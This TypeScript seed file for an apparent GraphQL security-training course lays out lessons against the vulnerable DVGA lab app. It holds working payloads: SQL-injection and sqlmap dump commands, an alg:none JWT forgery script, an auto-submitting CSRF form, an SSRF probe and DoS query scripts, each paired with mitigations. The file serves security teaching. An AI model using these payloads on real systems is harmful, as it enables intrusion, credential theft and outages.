import type { Atom, Chapter, Lesson } from "../types";

/* ════════════════════════════════════════════════════════════════════
   SEED — Black Hat GraphQL, Ch.1–10 (RangeForge Path C, PROJECT_PROMPT §13).
   Target is DVGA on :5013 in the synthetic lab. Every atom traces 1:1 to a
   corpus element; offensive atoms carry a mandatory mitigation note
   (§5.1 Defend beat / §4.7 Path G mirror). Post-exploitation / evasion /
   injection / forgery content sets ethics:true.
   ════════════════════════════════════════════════════════════════════ */

export const graphqlChapters: Chapter[] = [
  { id: "bh-gql-c1", bookSlug: "black-hat-graphql", number: 1, order: 1, title: "GraphQL Primer", summary: "SDL, object/scalar types, queries/mutations/subscriptions, the AST, over/under-fetch, REST vs GraphQL, introspection.", lessonIds: ["C1"] },
  { id: "bh-gql-c2", bookSlug: "black-hat-graphql", number: 2, order: 2, title: "Setting Up the Lab", summary: "Kali + Docker, DVGA on :5013, Beginner/Expert mode, and the GraphQL hacking tool arsenal.", lessonIds: ["C2"] },
  { id: "bh-gql-c3", bookSlug: "black-hat-graphql", number: 3, order: 3, title: "The GraphQL Attack Surface", summary: "Query anatomy, mutations (editPaste/createPaste), subscriptions over WebSocket, operation-name as input, the GraphQL Threat Matrix.", lessonIds: ["C3"] },
  { id: "bh-gql-c4", bookSlug: "black-hat-graphql", number: 4, order: 4, title: "Reconnaissance", summary: "Endpoint enumeration, __typename detection, the Nmap graphql-introspection NSE, Graphw00f fingerprinting, introspection + Voyager visualization.", lessonIds: ["C4"] },
  { id: "bh-gql-c5", bookSlug: "black-hat-graphql", number: 5, order: 5, title: "Denial of Service", summary: "Circular/recursive queries, field duplication, alias/directive overloading, circular fragments, array batching, and cost-analysis defenses.", lessonIds: ["C5"] },
  { id: "bh-gql-c6", bookSlug: "black-hat-graphql", number: 6, order: 6, title: "Information Disclosure", summary: "InQL schema extraction, __type bypass, field suggestions, Clairvoyance brute-forcing, and verbose error / stack-trace leakage.", lessonIds: ["C6"] },
  { id: "bh-gql-c7", bookSlug: "black-hat-graphql", number: 7, order: 7, title: "Authentication & Authorization Bypass", summary: "JWT structure, alg:none forgery, GraphQL Shield, alias-batched brute-forcing with CrackQL, operation-name spoofing, IDOR, X-Forwarded-For spoofing.", lessonIds: ["C7"] },
  { id: "bh-gql-c8", bookSlug: "black-hat-graphql", number: 8, order: 8, title: "Injection", summary: "SQL injection in filter args (SQLmap), OS command injection via systemDebug (Commix), and reflected/stored/DOM XSS.", lessonIds: ["C8"] },
  { id: "bh-gql-c9", bookSlug: "black-hat-graphql", number: 9, order: 9, title: "Request Forgery & Hijacking", summary: "CSRF (GET/POST/auto-submit), HTML-injection stored CSRF, SSRF via importPaste, and CSWSH Origin bypass with subscription exfil.", lessonIds: ["C9"] },
  { id: "bh-gql-c10", bookSlug: "black-hat-graphql", number: 10, order: 10, title: "Disclosed CVEs", summary: "ReDoS, GitLab circular introspection, Magento alias dup, WPGraphQL batching, Agoo circular fragments, SkyWalking SQLi, Playground XSS.", lessonIds: ["C10"] },
];

export const graphqlLessons: Lesson[] = [
  {
    id: "C1",
    chapterId: "bh-gql-c1",
    moduleCode: "C1",
    order: 1,
    title: "GraphQL Primer",
    summary: "Read SDL, understand the operation triad, and run your first introspection query against DVGA via GraphiQL.",
    atomIds: ["c1-sdl", "c1-firstquery", "c1-introspection"],
    beats: {
      concept: {
        heading: "One endpoint, a typed schema, three operation kinds",
        body: "GraphQL exposes a single endpoint described by an <span class=\"mono\">SDL</span> schema of object and scalar types. Clients send <span class=\"mono\">query</span>, <span class=\"mono\">mutation</span>, or <span class=\"mono\">subscription</span> operations, the server parses them into an <span class=\"mono\">AST</span>, and resolvers return exactly the fields requested. Unlike REST's fixed responses, this solves over- and under-fetching — but introspection makes the entire schema self-describing to anyone who asks.",
      },
      manualDo: {
        heading: "Your first query in GraphiQL",
        body: "Open the DVGA GraphiQL console on :5013 and request a couple of paste fields. The response mirrors the query shape exactly — that field-selection control is the whole point.",
        block: { lang: "graphql", label: "first-query.graphql", code: "query {\n  pastes {\n    title\n    content\n  }\n}" },
      },
      automate: {
        heading: "Ask the schema to describe itself",
        body: "A minimal introspection query returns every type name the server knows. This is the seed of all later recon — one POST and you have the type catalog.",
        block: { lang: "bash", code: "curl -s http://172.16.10.50:5013/graphql -H 'Content-Type: application/json' -d '{\"query\":\"{ __schema { types { name } } }\"}'" },
      },
      defend: {
        heading: "Introspection is a disclosure surface",
        body: "Production servers should disable introspection so the schema is not handed to attackers. Detection is straightforward: any query containing <span class=\"mono\">__schema</span> or <span class=\"mono\">__type</span> from an untrusted client is reconnaissance.",
        callout: { kind: "defense", text: "Disable introspection in production; alert on __schema / __type in inbound operations. This is the blue-team mirror for every recon atom." },
      },
    },
  },
  {
    id: "C2",
    chapterId: "bh-gql-c2",
    moduleCode: "C2",
    order: 1,
    title: "Setting Up the Lab",
    summary: "Stand up DVGA on :5013 with Docker, toggle Beginner/Expert mode, and assemble the GraphQL hacking tool arsenal.",
    atomIds: ["c2-dvga", "c2-mode", "c2-arsenal"],
    beats: {
      concept: {
        heading: "DVGA is the range; the arsenal is the toolkit",
        body: "The Damn Vulnerable GraphQL Application (DVGA) runs in Docker and exposes its endpoint on <span class=\"mono\">:5013</span>. It ships a <span class=\"mono\">Beginner</span> and an <span class=\"mono\">Expert</span> mode that change which defenses are active. Around it you assemble Altair, Burp, Clairvoyance, InQL, Graphw00f, BatchQL, GraphQL Cop, and CrackQL.",
      },
      manualDo: {
        heading: "Bring DVGA up",
        body: "Pull and run the DVGA container, then confirm the GraphiQL endpoint answers on :5013 in the lab network.",
        block: { lang: "bash", label: "run.sh", code: "docker run -t -p 5013:5013 -e WEB_HOST=0.0.0.0 dvga\ncurl -s -o /dev/null -w '%{http_code}\\n' http://172.16.10.50:5013/" },
      },
      automate: {
        heading: "Toggle Expert mode via header",
        body: "Difficulty is carried in a cookie/header; switching to Expert mode enables query-cost and depth defenses you must then work around. Scripting the toggle keeps each lab run reproducible.",
        block: { lang: "bash", code: "curl -s http://172.16.10.50:5013/difficulty -H 'Cookie: difficulty=hard'" },
      },
      defend: {
        heading: "Lab isolation is enforced, not requested",
        body: "DVGA is intentionally vulnerable, so it lives only in the isolated lab segment with default-deny egress. Nothing here can reach the internet or another learner's range.",
        callout: { kind: "note", text: "Zero egress is verified at provision time and in CI (PROJECT_PROMPT §12.1); a deliberately vulnerable app never touches a routable network." },
      },
    },
  },
  {
    id: "C3",
    chapterId: "bh-gql-c3",
    moduleCode: "C3",
    order: 1,
    title: "The GraphQL Attack Surface",
    summary: "Map query/mutation/subscription anatomy, exercise editPaste/createPaste, ride a subscription over WebSocket, and read the GraphQL Threat Matrix.",
    atomIds: ["c3-mutation", "c3-subscription", "c3-opname"],
    beats: {
      concept: {
        heading: "Every operation is reachable input",
        body: "Queries read, mutations write (<span class=\"mono\">createPaste</span>, <span class=\"mono\">editPaste</span>), and subscriptions stream over a WebSocket that opens with a <span class=\"mono\">101</span> handshake. Even the operation name is attacker-controlled input. The GraphQL Threat Matrix catalogs how each of these maps to a class of abuse.",
      },
      manualDo: {
        heading: "Write data with createPaste",
        body: "Send a mutation to create a paste, observe the server echoing back the chosen return fields, and note that the same mutation is the injection sink later chapters abuse.",
        block: { lang: "graphql", label: "create-paste.graphql", code: "mutation {\n  createPaste(title: \"recon\", content: \"hello\", public: true) {\n    paste { id title }\n  }\n}" },
      },
      automate: {
        heading: "Open a subscription over WebSocket",
        body: "Subscriptions upgrade the connection (HTTP 101) and then push data frames. The same channel becomes an exfiltration path in the CSWSH chapter, so understanding the handshake here pays off later.",
        block: { lang: "graphql", code: "subscription {\n  paste {\n    id\n    title\n    content\n  }\n}" },
      },
      defend: {
        heading: "Treat operation name and mutations as untrusted",
        body: "Because operation names and mutation arguments are client-supplied, every resolver must validate and authorize them server-side. Detection: log mutation volume per identity and alert on subscription upgrades from unexpected origins.",
        callout: { kind: "defense", text: "Authorize at the resolver, not the gateway; monitor mutation rate and WS-upgrade Origin to catch abuse of the write/stream surface." },
      },
    },
  },
  {
    id: "C4",
    chapterId: "bh-gql-c4",
    moduleCode: "C4",
    order: 1,
    title: "Reconnaissance",
    summary: "Enumerate the endpoint, detect GraphQL via __typename, fingerprint the engine with the Nmap NSE and Graphw00f, then visualize the schema in Voyager.",
    atomIds: ["c4-typename", "c4-nmap", "c4-graphw00f", "c4-voyager"],
    beats: {
      concept: {
        heading: "Find it, confirm it, fingerprint it",
        body: "Recon starts by locating the endpoint (often <span class=\"mono\">/graphql</span>), confirming it with a <span class=\"mono\">__typename</span> probe, and then fingerprinting the server engine. Graphw00f matches engine-specific behaviors, while introspection feeds GraphQL Voyager for a visual schema map. Even a tampered cookie can flip difficulty and widen what's visible.",
      },
      manualDo: {
        heading: "Confirm GraphQL with __typename",
        body: "A bare <span class=\"mono\">__typename</span> query is the cheapest positive signal that an endpoint speaks GraphQL — it returns the root type name and nothing sensitive.",
        block: { lang: "bash", code: "nmap -p 5013 --script graphql-introspection 172.16.10.50" },
      },
      automate: {
        heading: "Fingerprint the engine with Graphw00f",
        body: "Graphw00f sends a battery of malformed and edge-case queries and maps the responses to a specific server implementation. Knowing the engine narrows which CVEs and bypasses apply.",
        block: { lang: "bash", label: "fingerprint.sh", code: "graphw00f -d -f -t http://172.16.10.50:5013/graphql" },
      },
      defend: {
        heading: "Make fingerprinting noisy and detectable",
        body: "Engine fingerprinting relies on distinctive error and edge-case responses, so normalizing error formats blunts it. Detection: Graphw00f generates a recognizable burst of malformed queries from one source.",
        callout: { kind: "defense", text: "Normalize error responses to deny engine fingerprints; alert on a burst of malformed/introspection queries (the Graphw00f + NSE signature)." },
      },
    },
  },
  {
    id: "C5",
    chapterId: "bh-gql-c5",
    moduleCode: "C5",
    order: 1,
    title: "Denial of Service",
    summary: "Build Python DoS exploits — circular queries, field duplication, alias/directive overloading, batching — and verify defenses with GraphQL Cop and BatchQL.",
    atomIds: ["c5-circular", "c5-aliasoverload", "c5-batching", "c5-cop"],
    beats: {
      concept: {
        heading: "Cheap queries, expensive resolution",
        body: "A relationship cycle lets one short query expand to enormous resolver work via circular/recursive selection, field duplication, alias and directive overloading, or circular fragments. Array batching multiplies the blast radius in a single request. Defenses are cost analysis, depth limits, and Automatic Persisted Queries (<span class=\"mono\">APQ</span>).",
      },
      manualDo: {
        heading: "Hand-craft a circular query",
        body: "DVGA's paste/owner relationship is cyclic, so you can nest the selection deep enough to balloon execution cost from a tiny payload.",
        block: { lang: "graphql", label: "circular.graphql", code: "query {\n  pastes {\n    owner {\n      pastes {\n        owner {\n          pastes { id }\n        }\n      }\n    }\n  }\n}" },
      },
      automate: {
        heading: "Alias-overload it from Python",
        body: "Generate hundreds of aliases for the same costly field in one operation, then fire it. GraphQL Cop and BatchQL confirm whether depth/cost limits stop it.",
        block: { lang: "python", label: "alias_dos.py", code: "import requests\nq = \"query { \" + \" \".join(f'a{i}: systemHealth' for i in range(1000)) + \" }\"\nrequests.post('http://172.16.10.50:5013/graphql', json={'query': q})" },
        callout: { kind: "danger", text: "DoS payloads can exhaust a server — lab targets only, never a system you don't own or aren't authorized to test." },
      },
      defend: {
        heading: "Cost analysis, depth limits, APQ",
        body: "The fix is to reject queries above a cost or depth threshold before execution and to allowlist operations with Automatic Persisted Queries. GraphQL Cop and BatchQL double as detection: they reveal which guards are missing.",
        callout: { kind: "defense", text: "Enforce max depth + query-cost limits and APQ allowlisting; alert on high-alias-count or deeply-nested operations (the circular/batching signature)." },
      },
    },
  },
  {
    id: "C6",
    chapterId: "bh-gql-c6",
    moduleCode: "C6",
    order: 1,
    title: "Information Disclosure",
    summary: "Extract the schema with InQL, bypass introspection blocks via __type and field suggestions, brute the schema with Clairvoyance, and harvest verbose errors.",
    atomIds: ["c6-inql", "c6-typebypass", "c6-clairvoyance", "c6-errors"],
    beats: {
      concept: {
        heading: "The schema leaks even when introspection is off",
        body: "When introspection is enabled, InQL extracts the full schema directly. When it's disabled, the <span class=\"mono\">__type</span> query may still answer, and field-suggestion (edit-distance) error hints let Clairvoyance reconstruct types from a wordlist. Verbose errors and stack traces hand over the rest.",
      },
      manualDo: {
        heading: "Extract the schema with InQL",
        body: "Point InQL at the endpoint to pull the entire schema into queryable artifacts — every type, field, and argument the server exposes.",
        block: { lang: "bash", label: "inql.sh", code: "inql -t http://172.16.10.50:5013/graphql" },
      },
      automate: {
        heading: "Reconstruct a blocked schema with Clairvoyance",
        body: "With introspection disabled, Clairvoyance abuses field-suggestion hints and a wordlist to rebuild the schema field-by-field. The oracle compares your reconstruction against the Voyager-rendered ground truth.",
        block: { lang: "bash", label: "clairvoyance.sh", code: "clairvoyance -o schema.json -w wordlist.txt http://172.16.10.50:5013/graphql" },
        callout: { kind: "danger", text: "Schema brute-forcing is high-volume — lab targets only, never an unauthorized endpoint." },
      },
      defend: {
        heading: "Silence the hints and the stack traces",
        body: "Disable introspection AND field suggestions, and return generic errors that never include stack traces or type names. Detection: Clairvoyance produces a recognizable flood of near-miss field names.",
        callout: { kind: "defense", text: "Disable field suggestions + introspection and strip stack traces from errors; alert on bursts of mistyped field names (the Clairvoyance signature)." },
      },
    },
  },
  {
    id: "C7",
    chapterId: "bh-gql-c7",
    moduleCode: "C7",
    order: 1,
    title: "Authentication & Authorization Bypass",
    summary: "Forge an admin JWT (alg:none), brute alias-batched logins with CrackQL, spoof operation names, exploit IDOR, and bypass via X-Forwarded-For.",
    atomIds: ["c7-jwtnone", "c7-crackql", "c7-idor", "c7-xff"],
    beats: {
      concept: {
        heading: "Trust the token too much and it forges itself",
        body: "A JWT is header.payload.signature; if the server honors <span class=\"mono\">alg:none</span> it accepts an unsigned, attacker-edited payload. GraphQL Shield rules can be bypassed by alias-batched brute-forcing (CrackQL), operation-name spoofing, IDOR on object ids, and an <span class=\"mono\">X-Forwarded-For</span> spoof that fakes a trusted source.",
      },
      manualDo: {
        heading: "Forge an admin JWT with alg:none",
        body: "Rewrite the header to <span class=\"mono\">{\"alg\":\"none\"}</span>, flip the payload's role to admin, and drop the signature segment. A server that doesn't enforce the algorithm grants admin.",
        block: { lang: "python", label: "forge_jwt.py", code: "import base64, json\nh = base64.urlsafe_b64encode(b'{\"alg\":\"none\",\"typ\":\"JWT\"}').rstrip(b'=')\np = base64.urlsafe_b64encode(json.dumps({'user':'admin','role':'admin'}).encode()).rstrip(b'=')\nprint((h + b'.' + p + b'.').decode())" },
      },
      automate: {
        heading: "Brute logins with CrackQL",
        body: "CrackQL packs many credential guesses into a single aliased mutation, defeating naive per-request rate limits. Each alias is one login attempt evaluated in one round trip.",
        block: { lang: "bash", label: "crackql.sh", code: "crackql -t http://172.16.10.50:5013/graphql -q login.graphql -i creds.csv" },
        callout: { kind: "danger", text: "Credential brute-forcing and token forgery are abusive — lab targets only, never a real account or endpoint." },
      },
      defend: {
        heading: "Pin the algorithm, rate-limit per operation",
        body: "Explicitly verify the JWT signature with an allowlisted algorithm (never <span class=\"mono\">none</span>), enforce authorization per object (no IDOR), and rate-limit by counting aliased operations, not requests. Ignore client-supplied X-Forwarded-For.",
        callout: { kind: "defense", text: "Reject alg:none, authorize per-object to kill IDOR, count aliased mutations toward rate limits, and don't trust X-Forwarded-For (the CrackQL + spoof signature)." },
      },
    },
  },
  {
    id: "C8",
    chapterId: "bh-gql-c8",
    moduleCode: "C8",
    order: 1,
    title: "Injection",
    summary: "Extract data with SQLi in a filter arg via SQLmap, run OS commands through systemDebug with Commix, and land a stored XSS paste.",
    atomIds: ["c8-sqli", "c8-sqlmap", "c8-cmdi", "c8-xss"],
    beats: {
      concept: {
        heading: "GraphQL is a thin shell over old injection sinks",
        body: "Arguments flow into SQL, shell, and HTML contexts unchanged, so classic bugs resurface. A filter argument is vulnerable to error/union/blind <span class=\"mono\">SQLi</span>; the <span class=\"mono\">systemDebug</span> field shells out (OS command injection); and a paste's content renders into HTML (reflected/stored/DOM XSS).",
      },
      manualDo: {
        heading: "Inject into a filter argument",
        body: "Break out of the filter value with a UNION to read columns the field never intended to expose — the manual confirmation before you automate.",
        block: { lang: "graphql", label: "sqli.graphql", code: "query {\n  pastes(filter: \"x' UNION SELECT username,password FROM users-- -\") {\n    title\n    content\n  }\n}" },
      },
      automate: {
        heading: "Automate extraction with SQLmap",
        body: "Capture the vulnerable GraphQL POST and hand it to SQLmap to enumerate and dump the database. The oracle checks for the extracted user table.",
        block: { lang: "bash", label: "sqlmap.sh", code: "sqlmap -u http://172.16.10.50:5013/graphql --data='{\"query\":\"...filter...\"}' --dump" },
        callout: { kind: "danger", text: "Injection tooling can corrupt or exfiltrate data — lab targets only, never an unauthorized database." },
      },
      defend: {
        heading: "Parameterize, sandbox, and escape on output",
        body: "Use parameterized queries (no string-built SQL), never pass arguments to a shell, and contextually escape all output to stop XSS. Detection: WAF/IDS signatures for UNION/SQL keywords and shell metacharacters in GraphQL variables.",
        callout: { kind: "defense", text: "Parameterize SQL, remove systemDebug/shell sinks, output-encode HTML; alert on SQL keywords or shell metacharacters inside GraphQL arguments (the SQLmap/Commix signature)." },
      },
    },
  },
  {
    id: "C9",
    chapterId: "bh-gql-c9",
    moduleCode: "C9",
    order: 1,
    title: "Request Forgery & Hijacking",
    summary: "Build CSRF PoCs, store HTML-injection CSRF, probe SSRF via importPaste with Netcat, and hijack a subscription with a CSWSH Origin bypass.",
    atomIds: ["c9-csrf", "c9-ssrf", "c9-cswsh"],
    beats: {
      concept: {
        heading: "The victim's browser does the attack for you",
        body: "If a mutation accepts a GET or a simple-content-type POST, an auto-submitting HTML form forges it as <span class=\"mono\">CSRF</span>; stored HTML injection makes it persistent. The <span class=\"mono\">importPaste</span> field fetches a URL server-side (<span class=\"mono\">SSRF</span>), and a subscription WebSocket that doesn't validate <span class=\"mono\">Origin</span> can be hijacked for cross-site exfil (CSWSH).",
      },
      manualDo: {
        heading: "Auto-submit CSRF PoC",
        body: "Wrap a state-changing mutation in a form that posts on load, so merely visiting the page runs the mutation as the logged-in victim.",
        block: { lang: "html", label: "csrf.html", code: "<form action=\"http://172.16.10.50:5013/graphql\" method=\"POST\" enctype=\"text/plain\">\n  <input name='{\"query\":\"mutation{createPaste(title:\\\"csrf\\\",content:\\\"x\\\",public:true){paste{id}}}\",\"x\":\"' value='\"}'>\n</form>\n<script>document.forms[0].submit()</script>" },
      },
      automate: {
        heading: "Probe SSRF via importPaste",
        body: "Point importPaste at a Netcat listener you control inside the lab; the callback proves the server fetches attacker-chosen URLs server-side.",
        block: { lang: "bash", label: "ssrf-probe.sh", code: "nc -lvnp 8000 &\ncurl -s http://172.16.10.50:5013/graphql -H 'Content-Type: application/json' \\\n  -d '{\"query\":\"mutation{importPaste(host:\\\"172.16.10.99\\\",port:8000,path:\\\"/\\\",scheme:\\\"http\\\"){result}}\"}'" },
        callout: { kind: "danger", text: "SSRF and CSRF reach internal services — lab targets only, never against hosts you don't control." },
      },
      defend: {
        heading: "CSRF tokens, allowlists, and Origin checks",
        body: "Require CSRF tokens (or JSON-only mutations), allowlist importPaste destinations to block SSRF, and validate the WebSocket <span class=\"mono\">Origin</span> to stop CSWSH. Detection: state-changing GETs and subscription upgrades from foreign origins.",
        callout: { kind: "defense", text: "Enforce CSRF tokens / JSON-only, allowlist SSRF egress, validate WS Origin; alert on cross-origin mutations and subscription upgrades (the CSRF/SSRF/CSWSH signature)." },
      },
    },
  },
  {
    id: "C10",
    chapterId: "bh-gql-c10",
    moduleCode: "C10",
    order: 1,
    title: "Disclosed CVEs",
    summary: "Reproduce real GraphQL disclosures against unpatched/patched clones — Agoo circular fragments (CVE-2022-30288) and SkyWalking SQLi (CVE-2020-9483).",
    atomIds: ["c10-agoo", "c10-skywalking", "c10-playground"],
    beats: {
      concept: {
        heading: "Every technique you learned has a CVE in the wild",
        body: "The chapter's classes map to real disclosures: ReDoS and GitLab circular introspection, Magento alias duplication, WPGraphQL array batching, Agoo circular fragments (<span class=\"mono\">CVE-2022-30288</span>), Apache SkyWalking SQLi (<span class=\"mono\">CVE-2020-9483</span>), and Playground XSS (<span class=\"mono\">CVE-2021-41249</span>). You reproduce one against side-by-side unpatched and patched clones.",
      },
      manualDo: {
        heading: "Trigger Agoo's circular fragment DoS",
        body: "CVE-2022-30288 lets self-referential fragments recurse without bound on the Agoo engine. Send the cyclic fragment to the unpatched clone and watch resolution blow up.",
        block: { lang: "graphql", label: "agoo-cve.graphql", code: "query { ...A }\nfragment A on Query { ...B }\nfragment B on Query { ...A }" },
      },
      automate: {
        heading: "Reproduce SkyWalking SQLi (CVE-2020-9483)",
        body: "The SkyWalking GraphQL metric query passed an id straight into SQL. Drive SQLmap at the unpatched clone, then confirm the patched clone rejects the same payload.",
        block: { lang: "bash", label: "skywalking-cve.sh", code: "sqlmap -u http://172.16.10.50:5013/graphql --data='{\"query\":\"{ getValues(metric:{id:\\\"*\\\"}){ values{ value }}}\"}' --dump" },
        callout: { kind: "danger", text: "CVE reproduction runs real exploits — only against the provided unpatched/patched lab clones, never live software." },
      },
      defend: {
        heading: "Diff unpatched vs patched and confirm the fix",
        body: "Each disclosure ships a patched clone; the blue-team task is to verify the same payload that lands on the unpatched clone is rejected on the patched one, then write a detection for the attempt. Detection mirrors the underlying class — depth/cost for Agoo, SQL-keyword alerts for SkyWalking.",
        callout: { kind: "defense", text: "Patch promptly and pin dependencies; the same depth-limit / parameterization / output-encoding controls from Ch.5-9 neutralize these CVEs and seed the Path G mirror." },
      },
    },
  },
];

export const graphqlAtoms: Atom[] = [
  // ── C1 ──
  mkAtom({ id: "c1-sdl", lessonId: "C1", skillNodeId: "sn-gql-fund", kind: "concept", title: "SDL: object & scalar types", chapter: 1, listingRef: "Ch.1", exact: "type Paste { id: ID! title: String content: String owner: Owner }", explainer: "The Schema Definition Language declares the typed graph clients can traverse — the contract every operation is checked against.", difficulty: "beginner", state: "captured", xp: 25, srs: true }),
  mkAtom({ id: "c1-firstquery", lessonId: "C1", skillNodeId: "sn-gql-fund", kind: "command", title: "First GraphiQL query", chapter: 1, listingRef: "Ch.1", exact: "query { pastes { title content } }", explainer: "Field selection means the response mirrors the query shape exactly — solving REST's over/under-fetch.", difficulty: "beginner", state: "captured", xp: 25, srs: true }),
  mkAtom({ id: "c1-introspection", lessonId: "C1", skillNodeId: "sn-gql-fund", kind: "technique", title: "Minimal introspection query", chapter: 1, listingRef: "Ch.1", exact: "{ __schema { types { name } } }", explainer: "Introspection makes the schema self-describing; one POST yields the full type catalog that seeds all recon.", difficulty: "beginner", state: "captured", xp: 35, srs: true, mitigation: "Disable introspection in production; alert on __schema/__type in inbound operations.", ethics: false }),
  // ── C2 ──
  mkAtom({ id: "c2-dvga", lessonId: "C2", skillNodeId: "sn-gql-lab", kind: "toolInvocation", title: "Run DVGA on :5013", chapter: 2, listingRef: "run.sh", exact: "docker run -t -p 5013:5013 -e WEB_HOST=0.0.0.0 dvga", explainer: "Provision the Damn Vulnerable GraphQL Application as the Path C range target.", difficulty: "beginner", state: "available", xp: 40, srs: false, mitigation: "Deliberately vulnerable apps run only in the isolated, default-deny-egress lab segment.", ethics: false }),
  mkAtom({ id: "c2-mode", lessonId: "C2", skillNodeId: "sn-gql-lab", kind: "command", title: "Toggle Beginner/Expert mode", chapter: 2, listingRef: "Ch.2", exact: "curl -s http://172.16.10.50:5013/difficulty -H 'Cookie: difficulty=hard'", explainer: "Expert mode enables cost/depth defenses you must then work around — the difficulty ramp for later chapters.", difficulty: "beginner", state: "available", xp: 20, srs: false }),
  mkAtom({ id: "c2-arsenal", lessonId: "C2", skillNodeId: "sn-gql-lab", kind: "concept", title: "The GraphQL tool arsenal", chapter: 2, listingRef: "Ch.2", exact: "Altair, Burp, Clairvoyance, InQL, Graphw00f, BatchQL, GraphQL Cop, CrackQL", explainer: "Each tool maps to a phase: recon (Graphw00f/InQL), DoS testing (Cop/BatchQL), schema brute (Clairvoyance), auth brute (CrackQL).", difficulty: "beginner", state: "available", xp: 20, srs: true }),
  // ── C3 ──
  mkAtom({ id: "c3-mutation", lessonId: "C3", skillNodeId: "sn-gql-surface", kind: "technique", title: "createPaste / editPaste mutation", chapter: 3, listingRef: "Ch.3", exact: "mutation { createPaste(title: \"recon\", content: \"hello\", public: true) { paste { id title } } }", explainer: "Mutations are the write surface and the injection sink later chapters abuse; the return set is attacker-chosen.", difficulty: "beginner", state: "available", xp: 35, srs: true, mitigation: "Authorize mutations per-resolver; monitor mutation rate per identity.", ethics: false }),
  mkAtom({ id: "c3-subscription", lessonId: "C3", skillNodeId: "sn-gql-surface", kind: "technique", title: "Subscription over WebSocket (101)", chapter: 3, listingRef: "Ch.3", exact: "subscription { paste { id title content } }", explainer: "Subscriptions upgrade with HTTP 101 then push frames — the same channel becomes a CSWSH exfil path.", difficulty: "intermediate", state: "available", xp: 40, srs: true, mitigation: "Validate WebSocket Origin on subscription upgrades; alert on unexpected origins.", ethics: false }),
  mkAtom({ id: "c3-opname", lessonId: "C3", skillNodeId: "sn-gql-surface", kind: "concept", title: "Operation name as input", chapter: 3, listingRef: "GraphQL Threat Matrix", exact: "query AttackerControlled { __typename }", explainer: "The operation name is client-supplied and routable input; the Threat Matrix maps each surface to an abuse class.", difficulty: "beginner", state: "available", xp: 20, srs: true }),
  // ── C4 ──
  mkAtom({ id: "c4-typename", lessonId: "C4", skillNodeId: "sn-gql-recon", kind: "command", title: "__typename detection probe", chapter: 4, listingRef: "Ch.4", exact: "{ __typename }", explainer: "The cheapest positive signal that an endpoint speaks GraphQL — returns the root type name and nothing sensitive.", difficulty: "beginner", state: "available", xp: 25, srs: true, mitigation: "__typename alone is low-risk, but pair detection with introspection-block alerts.", ethics: false }),
  mkAtom({ id: "c4-nmap", lessonId: "C4", skillNodeId: "sn-gql-recon", kind: "toolInvocation", title: "Nmap graphql-introspection NSE", chapter: 4, listingRef: "Ch.4", exact: "nmap -p 5013 --script graphql-introspection 172.16.10.50", explainer: "The NSE script confirms a GraphQL endpoint and whether introspection is open in a single scan.", difficulty: "intermediate", state: "available", xp: 40, srs: false, mitigation: "Introspection-probe scans show as a recognizable burst; disable introspection to deny them.", ethics: false }),
  mkAtom({ id: "c4-graphw00f", lessonId: "C4", skillNodeId: "sn-gql-recon", kind: "toolInvocation", title: "Graphw00f engine fingerprint", chapter: 4, listingRef: "fingerprint.sh", exact: "graphw00f -d -f -t http://172.16.10.50:5013/graphql", explainer: "Maps engine-specific error and edge-case behavior to a server implementation, narrowing which CVEs apply.", difficulty: "intermediate", state: "available", xp: 50, srs: false, mitigation: "Normalize error responses to deny the fingerprint; alert on the malformed-query burst.", ethics: false, oracle: { mode: "assertion", match: "set_equality", field: "engine", expected: ["graphene"], normalize: ["lower", "unique"], threshold: { min_true_positives: 1, max_false_positives: 0 } } }),
  mkAtom({ id: "c4-voyager", lessonId: "C4", skillNodeId: "sn-gql-recon", kind: "technique", title: "Visualize schema in Voyager", chapter: 4, listingRef: "Ch.4", exact: "graphql-voyager --introspection schema.json", explainer: "Renders the introspected schema as a navigable graph — the ground truth later schema-brute labs are scored against.", difficulty: "intermediate", state: "available", xp: 35, srs: true, mitigation: "Voyager only works when introspection is exposed; disabling it removes the data source.", ethics: false }),
  // ── C5 ──
  mkAtom({ id: "c5-circular", lessonId: "C5", skillNodeId: "sn-gql-dos", kind: "technique", title: "Circular/recursive query DoS", chapter: 5, listingRef: "circular.graphql", exact: "query { pastes { owner { pastes { owner { pastes { id } } } } } }", explainer: "A relationship cycle lets a tiny query expand to enormous resolver work — the core DoS primitive.", difficulty: "intermediate", state: "available", xp: 55, srs: true, mitigation: "Enforce max query depth before execution; alert on deeply nested operations.", ethics: true }),
  mkAtom({ id: "c5-aliasoverload", lessonId: "C5", skillNodeId: "sn-gql-dos", kind: "codeListing", title: "Alias-overload DoS (Python)", chapter: 5, listingRef: "alias_dos.py", exact: "q = 'query { ' + ' '.join(f'a{i}: systemHealth' for i in range(1000)) + ' }'", explainer: "Hundreds of aliases for one costly field in a single operation multiply server work without raising request count.", difficulty: "intermediate", state: "available", xp: 70, srs: false, mitigation: "Count aliased fields toward query cost; reject high-alias operations.", ethics: true, oracle: { mode: "assertion", match: "canonical_hash", field: "blocked_in_expert", expected: ["true"], normalize: ["lower"] } }),
  mkAtom({ id: "c5-batching", lessonId: "C5", skillNodeId: "sn-gql-dos", kind: "technique", title: "Array batching amplification", chapter: 5, listingRef: "Ch.5", exact: "[{\"query\":\"{ systemHealth }\"}, {\"query\":\"{ systemHealth }\"}]", explainer: "Packing many operations into one batched request multiplies the blast radius and bypasses per-request limits.", difficulty: "intermediate", state: "available", xp: 50, srs: true, mitigation: "Cap batch size or disable array batching; alert on oversized operation arrays.", ethics: true }),
  mkAtom({ id: "c5-cop", lessonId: "C5", skillNodeId: "sn-gql-dos", kind: "toolInvocation", title: "GraphQL Cop / BatchQL defense check", chapter: 5, listingRef: "Ch.5", exact: "graphql-cop -t http://172.16.10.50:5013/graphql", explainer: "Audits which DoS guards (depth, cost, batching, APQ) are present — doubling as the blue-team verification step.", difficulty: "intermediate", state: "available", xp: 40, srs: false, mitigation: "Use the same tools defensively to confirm depth/cost/APQ are enforced.", ethics: false }),
  // ── C6 ──
  mkAtom({ id: "c6-inql", lessonId: "C6", skillNodeId: "sn-gql-disclose", kind: "toolInvocation", title: "InQL schema extraction", chapter: 6, listingRef: "inql.sh", exact: "inql -t http://172.16.10.50:5013/graphql", explainer: "With introspection enabled, InQL pulls the entire schema into queryable artifacts in one run.", difficulty: "intermediate", state: "available", xp: 45, srs: false, mitigation: "Disable introspection so InQL has nothing to extract.", ethics: false }),
